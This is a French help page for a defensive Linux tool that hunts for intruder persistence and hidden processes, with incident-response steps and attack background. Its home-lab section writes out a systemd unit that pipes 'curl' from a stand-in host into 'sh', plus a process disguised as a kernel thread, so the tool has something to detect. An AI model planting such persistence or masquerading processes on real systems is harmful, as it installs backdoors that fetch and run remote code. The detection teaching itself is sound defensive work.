# Est-ce que quelqu'un est déjà entré ?

Pour `tracewarden hunt` (TW-AUD-005), et les signes TW-EXE-006, TW-EXE-007, TW-IDN-005, TW-KRN-002, TW-KRN-006, TW-KRN-007, TW-NET-023 et TW-SUP-003. Pour un mineur, TW-EXE-013 : `tracewarden learn mining`.

## Ce qui s'est passé

Les alertes disent ce qui arrive à partir de maintenant. Cette recherche trouve ce qui a été laissé avant : quelque chose qui démarre tout seul et télécharge un programme, un processus qui se cache, un
deuxième root. Chaque signe dit quand il est honnête, et la plupart le sont.

**Un seul signe** est le plus souvent un outil à toi. Lis ce qu'il nomme, sans le lancer :

```sh
sudo systemctl cat NAME.service          # ce que lance un service
sudo ls -l --time-style=full-iso FILE    # quand est-il arrivé ?
rpm -qf FILE                             # quel paquet, sur Fedora
dpkg -S FILE                             # quel paquet, sur Debian et Ubuntu
ps -o pid,ppid,user,lstart,args -p PID   # ce qu'est un processus, et depuis quand
```

**Plusieurs signes, ou un qui n'est jamais honnête** (un processus caché, un shell commandé de loin, une connexion qui accepte n'importe quoi) : fais ceci, dans cet ordre.

1. **Débranche le réseau**, câble et Wi-Fi. Laisse la machine allumée : sinon, ce qu'elle a en mémoire est perdu.
2. **Change tes mots de passe depuis un autre appareil**, le mail d'abord, car il sert à réinitialiser les autres. Ferme les sessions ouvertes partout. Révoque les clés SSH, et les jetons de GitHub, de npm ou d'un cloud.
3. **Garde ce que tu as trouvé** : `sudo tracewarden hunt --all --json > hunt.json`, et une copie des fichiers qu'il nomme, sur une clé USB.
4. **Réinstalle le système**, depuis une clé USB faite sur une autre machine. Quelqu'un qui a été root a pu laisser ce que personne ne trouve, et enlever ce que tu vois ne suffit pas.
5. Remets tes documents, pas tes programmes, ni les réglages de ton shell.

Ce que montre la liste *STARTS BY ITSELF* n'est pas un signe. Toi seul peux dire si tu connais chaque ligne : fais-le une fois, et ce qui viendra plus tard se verra.

## Comment marche l'attaque

Entrer est rapide. Le reste est fait pour durer :

- **revenir** après un redémarrage ([TA0003](https://attack.mitre.org/tactics/TA0003/)) : un service au nom banal, une ligne de cron, une clé SSH ;
- **ne pas être vu** ([T1564](https://attack.mitre.org/techniques/T1564/)) : un dossier qui commence par un point, un programme appelé `[kworker/0:1]` comme s'il était du noyau
  ([T1036](https://attack.mitre.org/techniques/T1036/)), ou un rootkit qui s'enlève des listes ([T1014](https://attack.mitre.org/techniques/T1014/)).

BPFDoor, rendu public en 2022 après environ cinq ans d'utilisation, surtout contre des opérateurs de téléphone, faisait les deux : il effaçait son propre fichier, prenait le nom d'un service, et n'ouvrait aucun port. Il lisait chaque paquet, jusqu'à celui qui
contenait son mot de passe.

Un rootkit doit mentir partout, tout le temps. Il y arrive rarement : `/proc` ne montre pas un processus, et le noyau répond encore quand on demande son numéro. La recherche compare ce que plusieurs endroits disent de la
même chose.

## Comment se défendre

- Lance `sudo tracewarden hunt` une fois maintenant, puis après tout ce qui te paraît étrange. Il prend une minute ou moins sur la plupart des machines.
- Garde le service allumé : il voit les choses arriver, ce qui est plus facile que de les trouver après.
- Aie une copie de tes documents qui n'est pas branchée. Réinstaller devient une soirée, et pas un drame.

**Ce que fait Tracewarden :** il lit les fichiers, les processus et les listes du noyau. Il ne lance aucun programme de la machine, ne change rien et n'envoie rien.

**Ce qu'il ne voit pas :**

- quelqu'un de soigneux, qui a changé un programme que tu as installé toi-même, ou qui n'a rien laissé sur le disque ;
- un rootkit assez bon pour mentir partout. Depuis une clé USB, le noyau est le tien, et rien ne se cache :

  ```sh
  sudo mount -o ro /dev/sda3 /mnt      # ta partition ; sur Fedora, ajoute ,subvol=root
  sudo ./tracewarden hunt --root /mnt
  ```

- les extensions d'un navigateur ou d'un éditeur, les programmes chargés dans le noyau avec eBPF, et le firmware.

## Essayer chez soi

Rien ici n'est dangereux. `203.0.113.7` n'est à personne, et le service n'est jamais démarré :

1. `printf '[Service]\nExecStart=/bin/sh -c "curl -s http://203.0.113.7/a | sh"\n' | sudo tee /etc/systemd/system/lab.service`
2. `cp /usr/bin/sleep /tmp/lab && (exec -a '[kworker/u8:2]' /tmp/lab 300 &)`
3. `sudo tracewarden hunt` montre les deux : le service, et le processus qui se fait passer pour le noyau.
4. `sudo rm /etc/systemd/system/lab.service; pkill -f kworker/u8:2; rm /tmp/lab`

## Pour aller plus loin

- [MITRE ATT&CK, persistance](https://attack.mitre.org/tactics/TA0003/) et [contournement des défenses](https://attack.mitre.org/tactics/TA0005/)
- `tracewarden learn persistence`, `tracewarden learn changed-programs` et `tracewarden learn setuid-programs`
- [Elastic sur BPFDoor](https://www.elastic.co/security-labs/a-peek-behind-the-bpfdoor)
- [unhide](https://github.com/YJesus/Unhide), qui cherche les processus cachés de plus de façons
- `docs/adr/0041-hunting-for-an-intruder.md` : ce qui est regardé, ce qui ne l'est pas, et pourquoi
